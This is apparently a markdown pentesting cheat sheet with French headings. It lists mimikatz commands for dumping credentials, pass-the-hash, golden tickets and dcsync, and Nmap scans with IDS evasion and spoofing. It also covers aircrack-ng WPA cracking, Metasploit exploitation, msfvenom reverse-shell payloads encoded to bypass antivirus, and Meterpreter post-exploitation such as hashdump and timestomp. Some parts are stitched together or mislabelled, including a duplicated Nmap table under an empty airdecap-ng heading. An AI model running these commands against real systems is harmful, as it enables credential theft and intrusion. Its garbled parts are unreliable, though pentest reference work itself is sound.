Commentaire : 
balise zero-md dans un fichier HTML

Utliser GitHub avec Wikipedia pour héberger les markdown - public en lecture


# OUTILS DE PENTESTING


1. ## mimikatz

### MODULES

#### standard
This is the main module of mimikatz, it contains quick commands to operate with the tool. For this particular one, no need to prefix command by the module name (but it works too), eg: exit is the same as standard:­:exit.
privilege. This module provides some commands to manipulate privilege on mimikatz process.

#### crypto
This module, one of the oldest, plays with CryptoAPI functions. Basically it's a little certutil that benefit of token impersonation, patch legacy CryptoAPI functions and patch CNG key isolation service.

::capi

crypto::cng

crypto::certificates /export

crypto::certificates /export /systemstore:CERT_SYSTEM_STORE_LOCAL_MACHINE

crypto::keys /export

crypto::keys /machine /export


#### sekurlsa
This module extracts passwords, keys, pin codes, tickets from the memory of lsass (Local Security Authority Subsystem Service)

sekurlsa::logonpasswords

sekurlsa::logonPasswords full

sekurlsa::tickets /export

sekurlsa::pth /user:Administrateur /domain:winxp /ntlm:f193d757b4d487ab7e5a3743f038f713 /run:cmd


#### kerberos
This module can be used without any privilege. It permits to play with official Microsoft Kerberos API and to create offline 'Golden tickets', free, long duration TGT tickets for any users

kerberos::list /export

kerberos::ptt c:\chocolate.kirbi

kerberos::golden /admin:administrateur /domain:chocolate.local /sid:S-1-5-21-130452501-2365100805-3685010670 /krbtgt:310b643c5316c8c3c70a10cfb17e2e31 /ticket:chocolate.kirbi


#### lsadump
This module interacts with the Windows Local Security Authority (LSA) to extract creden­tials. Most of these commands require either debug rights (privlege­::debug) or local System. By default, the Administrators group has Debug rights. Debug still has to be “activ­ated” by running “privi­leg­e::­debug”.

lsadump::sam

lsadump::secrets

lsadump::cache

token::revert

lsadump::dcsync /user:domain\krbtgt /domain:lab.local


#### vault
This module dumps passwords saved in the Windows Vault.

vault::cred

vault::list

token::elevate

vault::cred

vault::list



# DDoS tools 

2. ## Nmap

### Host discovery and identification


Scan a single IP :
nmap 192.168.1.1   

Scan specific IPs :
```
nmap 192.168.1.1 192.168.2.1  
```

Scan a range :
```
nmap 192.168.1.1-254  
```

Scan a domain :
```
nmap scanme.nmap.org  
```

Scan using CIDR notation :
```
nmap 192.168.1.0/24  
```

Scan targets from a file : 
```
nmap -iL targets.txt  
```

Scan 100 random hosts :
```
nmap -iR 100  
```

Exclude listed hosts : 
```
nmap -exclude 192.168.1.1
```

### Nmap Scan Techniques

port scan (Default) : 
```
nmap 192.168.1.1 -sS  TCP SYN 
``` 

TCP connect port scan (Default without root privilege) :
```
nmap 192.168.1.1 -sT   
```

UDP port scan : 
```
nmap 192.168.1.1 -sU   
```

TCP ACK port scan : 
```
nmap 192.168.1.1 -sA   
```

TCP Window port scan : 
```
nmap 192.168.1.1 -sW   
```

TCP Maimon port scan : 
```
nmap 192.168.1.1 -sM   
```

### Host Discovery

No Scan. List targets only
```
nmap 192.168.1.1-3 -sL  
```
Disable port scanning. Host discovery only.
```
nmap 192.168.1.1/24 -sn  
```
Disable host discovery. Port scan only.
```
nmap 192.168.1.1-5 -Pn  
```
TCP SYN discovery on port x.Port 80 by default
```
nmap 192.168.1.1-5 -PS22-25,80  
```
TCP ACK discovery on port x.Port 80 by default
```
nmap 192.168.1.1-5 -PA22-25,80  
```
UDP discovery on port x.Port 40125 by default
```
nmap 192.168.1.1-5 -PU53  
```
ARP discovery on local network
```
nmap 192.168.1.1-1/24 -PR  
```
Never do DNS resolution :
```
nmap 192.168.1.1 -n  
```

### Port Specification

Port scan for port x
```
nmap 192.168.1.1 -p 21  
```
Port range
```
nmap 192.168.1.1 -p 21-100  
```
Port scan multiple TCP and UDP ports
```
nmap 192.168.1.1 -p U:53,T:21-25,80  
```
Port scan all ports
```
nmap 192.168.1.1 -p-  
```
Port scan from service name
```
nmap 192.168.1.1 -p http,https  
```
Fast port scan (100 ports)
```
nmap 192.168.1.1 -F  
```
Port scan the top x ports
```
nmap 192.168.1.1 -top-ports 2000  
```
Leaving off initial port in range makes the scan start at port 1
```
nmap 192.168.1.1 -p-65535  
```
Leaving off end port in rangemakes the scan go through to port 65535
```
nmap 192.168.1.1 -p0-  
```

### Service and Version Detection

Attempts to determine the version of the service running on port
```
nmap 192.168.1.1 -sV  
```
Intensity level 0 to 9. Higher number increases possibility of correctness
```
nmap 192.168.1.1 -sV -version-intensity 8   
```
Enable light mode. Lower possibility of correctness. Faster
```
nmap 192.168.1.1 -sV -version-light  
```
Enable intensity level 9. Higher possibility of correctness. Slower
```
nmap 192.168.1.1 -sV -version-all  
```
Enables OS detection, version detection, script scanning, and traceroute
```
nmap 192.168.1.1 -A  
```

### OS Detection
Remote OS detection using TCP/IP stack fingerprinting
```
nmap 192.168.1.1 -O  
```
If at least one open and one closed TCP port are not found it will not try OS detection against host
```
nmap 192.168.1.1 -O -osscan-limit  
```
Makes Nmap guess more aggressively
```
nmap 192.168.1.1 -O -osscan-guess  
```
Set the maximum number x of OS detection tries against a target
```
nmap 192.168.1.1 -O -max-os-tries 1  
```
Enables OS detection, version detection, script scanning, and traceroute
```
nmap 192.168.1.1 -A  
```
### Timing and Performance

Paranoid (0) Intrusion Detection System evasion
```
nmap 192.168.1.1 -T0  
```
Sneaky (1) Intrusion Detection System evasion
```
nmap 192.168.1.1 -T1  
```
Polite (2) slows down the scan to use less bandwidth and use less target machine resources
```
nmap 192.168.1.1 -T2  
```
Normal (3) which is default speed
```
nmap 192.168.1.1 -T3  
```
Aggressive (4) speeds scans; assumes you are on a reasonably fast and reliable network
```
nmap 192.168.1.1 -T4 
```
Insane (5) speeds scan; assumes you are on an extraordinarily fast network
```
nmap 192.168.1.1 -T5  
```

### Timing and Performance Switches

-min-rtt-timeout/max-rtt-timeout/initial-rtt-timeout <time> | 1s; 4m; 2h | Specifies probe round trip time

-min-hostgroup/max-hostgroup <size<size> | 50; 1024 | Parallel host scan group sizes

-min-parallelism/max-parallelism <numprobes> | 10; 1 | Probe parallelization

-max-retries <tries> | 3 | Specify the maximum number of port scan probe retransmissions

-min-rate <number> | 100 | Send packets no slower than <number> per second

-max-rate <number> | 100 | Send packets no faster than <number> per second

### NSE Scripts

Scan with default NSE scripts. Considered useful for discovery and safe
```
nmap 192.168.1.1 -sC  
```
Scan with default NSE scripts. Considered useful for discovery and safe
```
nmap 192.168.1.1 -script default  
```
Scan with a single script. Example banner
```
nmap 192.168.1.1 -script=banner  
```
Scan with a wildcard. Example http
```
nmap 192.168.1.1 -script=http*  
```
Scan with two scripts. Example http and banner
```
nmap 192.168.1.1 -script=http,banner  
```
Scan default, but remove intrusive scripts
```
nmap 192.168.1.1 -script "not intrusive"  
```
NSE script with arguments
```
nmap -script snmp-sysdescr -script-args snmpcommunity=admin 192.168.1.1  
```

### Useful NSE Script Examples

http site map generator
```
nmap -Pn -script=http-sitemap-generator scanme.nmap.org  
```
Fast search for random web servers
```
nmap -n -Pn -p 80 -open -sV -vvv -script banner,http-title -iR 1000  
```
Brute forces DNS hostnames guessing subdomains
```
nmap -Pn -script=dns-brute domain.com  
```
Safe SMB scripts to run
```
nmap -n -Pn -vv -O -sV -script smb-enum*,smb-ls,smb-mbenum,smb-os-discovery,smb-s*,smb-vuln*,smbv2* -vv 192.168.1.1  
```
Whois query
```
nmap -script whois* domain.com  
```
Detect cross site scripting vulnerabilities
```
nmap -p80 -script http-unsafe-output-escaping scanme.nmap.org  
```
Check for SQL injections
```
nmap -p80 -script http-sql-injection scanme.nmap.org 
```

### Firewall / IDS Evasion and Spoofing

Requested scan (including ping scans) use tiny fragmented IP packets. Harder for packet filters
```
nmap 192.168.1.1 -f  
```
Set your own offset size
```
nmap 192.168.1.1 -mtu 32  
```
Send scans from spoofed IPs
```
nmap -D 192.168.1.101,192.168.1.102,192.168.1.103,192.168.1.23 192.168.1.1  
```
Above example explained
```
nmap -D decoy-ip1,decoy-ip2,your-own-ip,decoy-ip3,decoy-ip4 remote-host-ip  
```
Scan Facebook from Microsoft (-e eth0 -Pn may be required)
```
nmap -S www.microsoft.com www.facebook.com  
```
Use given source port number
```
nmap -g 53 192.168.1.1  
```
Relay connections through HTTP/SOCKS4 proxies
```
nmap -proxies http://192.168.1.1:8080, http://192.168.1.2:8080 192.168.1.1  
```
Appends random data to sent packets
```
nmap -data-length 200 192.168.1.1 
```
### Output

Normal output to the file normal.file
```
nmap 192.168.1.1 -oN normal.file  
```
XML output to the file xml.file
```
nmap 192.168.1.1 -oX xml.file  
```
Grepable output to the file grep.file
```
nmap 192.168.1.1 -oG grep.file  
```
Output in the three major formats at once
```
nmap 192.168.1.1 -oA results  
```
Grepable output to screen. -oN -, -oX - also usable
```
nmap 192.168.1.1 -oG -  
```
Append a scan to a previous scan file
```
nmap 192.168.1.1 -oN file.file -append-output  
```
Increase the verbosity level (use -vv or more for greater effect)
```
nmap 192.168.1.1 -v  
```
Increase debugging level (use -dd or more for greater effect)
```
nmap 192.168.1.1 -d  
```
Display the reason a port is in a particular state, same output as -vv
```
nmap 192.168.1.1 -reason  
```
Only show open (or possibly open) ports
```
nmap 192.168.1.1 -open  
```
Show all packets sent and received
```
nmap 192.168.1.1 -T4 -packet-trace  
```
Shows the host interfaces and routes
```
nmap -iflist  
```
Resume a scan
```
nmap -resume results.file  
```

### Helpful Nmap Output examples

Scan for web servers and grep to show which IPs are running web servers
```
nmap -p80 -sV -oG - -open 192.168.1.1/24 \| grep open 
```
Generate a list of the IPs of live hosts
```
nmap -iR 10 -n -oX out.xml \| grep "Nmap" \| cut -d " " -f5 > live-hosts.txt 
```
Append IP to the list of live hosts
```
nmap -iR 10 -n -oX out2.xml \| grep "Nmap" \| cut -d " " -f5 >> live-hosts.txt 
```
Compare output from nmap using the ndif
```
ndiff scanl.xml scan2.xml 
```
Convert nmap xml files to html files
```
xsltproc nmap.xml -o nmap.html 
```
Reverse sorted list of how often ports turn up
```
grep " open " results.nmap \| sed -r ‘s/ +/ /g’ \| sort \| uniq -c \| sort -rn \| less 
```

### Miscellaneous Nmap Flags

-6 | nmap -6 2607:f0d0:1002:51::4 | Enable IPv6 scanning

-h | nmap -h | nmap help screen

### Other Useful Nmap Commands

Discovery only on ports x, no port scan
```
nmap -iR 10 -PS22-25,80,113,1050,35000 -v -sn 
```
Arp discovery only on local network, no port scan
```
nmap 192.168.1.1-1/24 -PR -sn -vv 
```
Traceroute to random targets, no port scan
```
nmap -iR 10 -sn -traceroute 
```
Query the Internal DNS for hosts, list targets only
```
nmap 192.168.1.1-50 -sL -dns-server 192.168.1.1  
```
Show the details of the packets that are sent and received during a scan and capture the traffic.
```
nmap 192.168.1.1 --packet-trace
```


# WIFI HACKING

3. ## Aircrack 

### Linux Basics
Specifies your current directory
```
pwd 
```
List contents of the current directory
```
ls 
```
removes the file words.txt
```
rm words.txt 
```
Recursively removes the directory folder
```
rm -r folder
```
End a program
```
ctrl+c
```
List network interfaces
```
ifconfig
```
Opens the help manual for the specified application
```
man application
```

### airmon-ng
ShowShow current interfaces
```
airmon-ng  
```
Start monitoring on the specified interface
```
airmong-ng start wlan# 
```
Stop monitoring on the specified interface
```
airmong-ng start wlan# 
```
### airodump-ng
```
airodump-ng <options> <mon#>
```
Start a collecton called prac on mon0
```
airodump-ng -w prac mon0 
```
Start a collecton on channel *8* using mon0
```
airodump-ng --channel 8 mon0 
```
Start a collection, outputting to a .pcap file using mon0
```
airodump-ng --output­format pcap mon0 
```
 Available formats are: pcap, ivs, csv, csv, gps, kismet and/or netxml
```
airodump-ng --bssid ##:##:­##:­##:­##:## mon0 Starts collecting on BSSID ##:##:­##:­##:­##:## using mon0
```
Starts collecting on ESSID Redback using mon0
```
airodump-ng --essid Redback mon0 
```
Starts collecting on mon0 while excluding unasso­ciated clients
```
airodump-ng -a mon0 
```
### aircrack-ng

```
aircrack-ng <op­tio­ns> <.c­ap/.ivs file>
```

Attemtps to crack the WEP encryption on prac.cap :
```
aircrack-ng prac.cap
```

Attemtps to crack the WEP encryption on prac.cap and saves it to password.txt :
```
aircrack-ng -l passwo­rd.txt prac.cap
```

Attemtps to crack the WPA encryption on prac.cap using the darkc0de.lst dictionary :
```
aircrack-ng -w darkc0­de.lst prac.cap
```


### airdecap-ng



-O	nmap 192.168.1.1 -O	[Remote OS detection](https://stationx.net/nmap-os-detection/) using TCP/IP stack fingerprinting
-O -osscan-limit	nmap 192.168.1.1 -O -osscan-limit	If at least one open and one closed TCP port are not found it will not try OS detection against host
-O -osscan-guess	nmap 192.168.1.1 -O -osscan-guess	Makes Nmap guess more aggressively
-O -max-os-tries	nmap 192.168.1.1 -O -max-os-tries 1	Set the maximum number x of OS detection tries against a target
-A	nmap 192.168.1.1 -A	Enables OS detection, version detection, script scanning, and traceroute


# FRAMEWORK

The Metasploit Project is a computer security project that provides information on vulnerabilities, helping in the development of penetration tests and IDS signatures.

Metasploit is a popular tool used by pentest experts. I have prepared a document for you to learn.

## Metasploit :

#### Search for module:

```
msf > search [regex]
```

#### Specify and exploit to use:

```
msf > use exploit/[ExploitPath]
```

#### Specify a Payload to use:

```
msf > set PAYLOAD [PayloadPath]
```

#### Show options for the current modules:

```
msf > show options
```

#### Set options:

```
msf > set [Option] [Value]
```

#### Start exploit:

```
msf > exploit 
```

### Useful Auxiliary Modules


#### Port Scanner:

```
msf > use auxiliary/scanner/portscan/tcp
msf > set RHOSTS 10.10.10.0/24
msf > run
```

#### DNS Enumeration:

```
msf > use auxiliary/gather/dns_enum
msf > set DOMAIN target.tgt
msf > run
```

#### FTP Server:

```
msf > use auxiliary/server/ftp
msf > set FTPROOT /tmp/ftproot
msf > run
```

#### Proxy Server:

```
msf > use auxiliary/server/socks4
msf > run 
```

## msfvenom :

The msfvenom tool can be used to generate Metasploit payloads (such as Meterpreter) as standalone files and optionally encode 
them. This tool replaces the former msfpayload and msfencode tools. Run with ‘'-l payloads’ to get a list of payloads.

```
$ msfvenom –p [PayloadPath]
–f [FormatType]
LHOST=[LocalHost (if reverse conn.)]
LPORT=[LocalPort]
```

Example :

Reverse Meterpreter payload as an executable and redirected into a file:

```
$ msfvenom -p windows/meterpreter/
reverse_tcp -f exe LHOST=10.1.1.1
LPORT=4444 > met.exe
```

Format Options (specified with –f) --help-formats – List available output formats

exe – Executable
pl – Perl
rb – Ruby
raw – Raw shellcode
c – C code

Encoding Payloads with msfvenom

The msfvenom tool can be used to apply a level of encoding for anti-virus bypass. Run with '-l encoders'
to get a list of encoders.

```
$ msfvenom -p [Payload] -e [Encoder] -f
[FormatType] -i [EncodeInterations]
LHOST=[LocalHost (if reverse conn.)]
LPORT=[LocalPort]
```

Example

Encode a payload from msfpayload 5 times using shikata-ga-nai encoder and output as executable:

```
$ msfvenom -p windows/meterpreter/
reverse_tcp -i 5 -e x86/shikata_ga_nai -f
exe LHOST=10.1.1.1 LPORT=4444 > mal.exe
```

### Metasploit Meterpreter

#### Base Commands: 

? / help: Display a summary of commands exit / quit: Exit the Meterpreter session

sysinfo: Show the system name and OS type

shutdown / reboot: Self-explanatory

File System Commands:

cd: Change directory

lcd: Change directory on local (attacker's) machine

pwd / getwd: Display current working directory

ls: Show the contents of the directory

cat: Display the contents of a file on screen

download / upload: Move files to/from the target machine

mkdir / rmdir: Make / remove directory

edit: Open a file in the default editor (typically vi)

Process Commands:

getpid: Display the process ID that Meterpreter is running inside.

getuid: Display the user ID that Meterpreter is running with.

ps: Display process list.

kill: Terminate a process given its process ID.

execute: Run a given program with the privileges of the process the Meterpreter is loaded in.

migrate: Jump to a given destination process ID

- Target process must have same or lesser privileges

- Target process may be a more stable process

- When inside a process, can access any files that process has a lock on.

#### Network Commands:

ipconfig: Show network interface information

portfwd: Forward packets through TCP session

route: Manage/view the system's routing table

#### Misc Commands:

idletime: Display the duration that the GUI of thetarget machine has been idle.

uictl [enable/disable] [keyboard/mouse]: Enable/disable either the mouse or keyboard of the target machine.

screenshot: Save as an image a screenshot of the target machine.

#### Additional Modules:

use [module]: Load the specified module

Example:

use priv: Load the priv module

hashdump: Dump the hashes from the box

timestomp:Alter NTFS file timestamps

### Managing Sessions

#### Multiple Exploitation: 

Run the exploit expecting a single session that is immediately backgrounded:

```
msf > exploit -z
```

Run the exploit in the background expecting one or more sessions that are immediately backgrounded:

```
msf > exploit –j
```

#### List all current jobs (usually exploit listeners):

```
msf > jobs –l
```

#### Kill a job:

```
msf > jobs –k [JobID]
```

### Multiple Sessions:

#### List all backgrounded sessions:

```
msf > sessions -l
```

#### Interact with a backgrounded session:

```
msf > session -i [SessionID]
```

#### Background the current interactive session:

```
meterpreter > <Ctrl+Z>
or
meterpreter > background
```

#### Routing Through Sessions:

All modules (exploits/post/aux) against the target subnet mask will be pivoted through this session.

```
msf > route add [Subnet to Route To]
[Subnet Netmask] [SessionID]
```

